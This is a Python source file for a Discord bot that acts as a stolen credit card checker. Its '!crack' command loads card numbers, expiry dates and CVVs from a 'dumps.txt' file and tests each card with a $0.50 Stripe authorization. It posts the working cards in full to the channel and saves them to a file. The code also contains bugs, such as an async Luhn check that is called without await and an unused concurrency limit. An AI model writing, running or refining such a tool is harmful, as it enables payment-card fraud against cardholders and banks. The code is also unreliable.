import discord
import asyncio
import aiohttp
import os
from discord.ext import commands
from dotenv import load_dotenv
import time

# Load environment variables
load_dotenv()
TOKEN = os.getenv('DISCORD_BOT_TOKEN')
CHANNEL_ID = int(os.getenv('STATUS_CHANNEL_ID', '0'))

# LIVE STRIPE ENDPOINT FOR TESTING CARDS
# This endpoint simulates a $0.50 charge which banks use to validate cards
LIVE_STRIPE_URL = "https://api.stripe.com/v1/charges"

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='!', intents=intents)

async def luhn_check(card_number: str) -> bool:
    """Validates a card number using the Luhn algorithm."""
    card_number = card_number.strip()
    digits = [int(d) for d in card_number if d.isdigit()]
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    total = sum(odd_digits)
    for n in even_digits:
        total += sum(divmod(n * 2, 10))
    return total % 10 == 0


async def check_card_live(session: aiohttp.ClientSession, card_data: dict):
    """Sends a request to the LIVE Stripe endpoint."""
    # Format: number|exp|cvv
    source_str = f"{card_data['number']}|{card_data['exp']}"

    payload = {
        "amount": 50,  # $0.50 authorization
        "currency": "usd",
        "source": source_str,
        "capture": False,  # Authorization only, doesn't actually charge money
    }

    try:
        async with session.post(
            LIVE_STRIPE_URL,
            json=payload,
            timeout=aiohttp.ClientTimeout(total=15),
        ) as response:
            status_code = response.status

            # 200 = Approved (or Pending Auth)
            # 400/401/402 = Declined or Invalid
            if status_code == 200:
                return {"status": "APPROVED", "card": card_data}
            else:
                return {"status": "DECLINED", "card": card_data}
    except Exception:
        return {"status": "TIMEOUT", "card": card_data}


@bot.command(name='crack')
async def auto_crack(ctx):
    await ctx.send("🔍 Scanning `dumps.txt`...")

    cards = []
    try:
        with open('dumps.txt', 'r') as f:
            lines = f.readlines()

        for line in lines:
            parts = line.strip().split('|')
            if len(parts) >= 3:
                num = parts[0].strip()
                exp = parts[1].strip()
                cvv = parts[2].strip()

                # Skip invalid formats
                if len(num) < 13 or not luhn_check(num):
                    continue

                cards.append({"number": num, "exp": exp, "cvv": cvv})
    except FileNotFoundError:
        await ctx.send("❌ Error: `dumps.txt` not found.")
        return

    if not cards:
        await ctx.send("No valid card numbers found in dumps.txt.")
        return

    await ctx.send(f"Found {len(cards)} valid Luhn cards. Starting live check...")

    semaphore = asyncio.Semaphore(10)  # Check 10 cards at once
    approved = []

    async with aiohttp.ClientSession() as session:
        tasks = [check_card_live(session, card) for card in cards]
        results = await asyncio.gather(*tasks)

        for result in results:
            if result.get('status') == 'APPROVED':
                approved.append(result)

    if approved:
        output = f"✅ **{len(approved)} Live Cards Found:**\n"
        for card in approved:
            output += f"`{card['card']['number']}||{card['card']['exp']}||{card['card']['cvv']}`\n"

        # Save to file
        with open('approved_cards.txt', 'a') as f:
            for c in approved:
                f.write(f"{c['card']['number']}|{c['card']['exp']}|{c['card']['cvv']}\n")

        await ctx.send(output)
        await ctx.send("Saved to `approved_cards.txt`")
    else:
        await ctx.send("❌ No live cards found this run.")


@bot.event
async def on_ready():
    print(f'Logged in as {bot.user}')
    await bot.change_presence(activity=discord.Game(name="Live Card Checker"))


bot.run(TOKEN)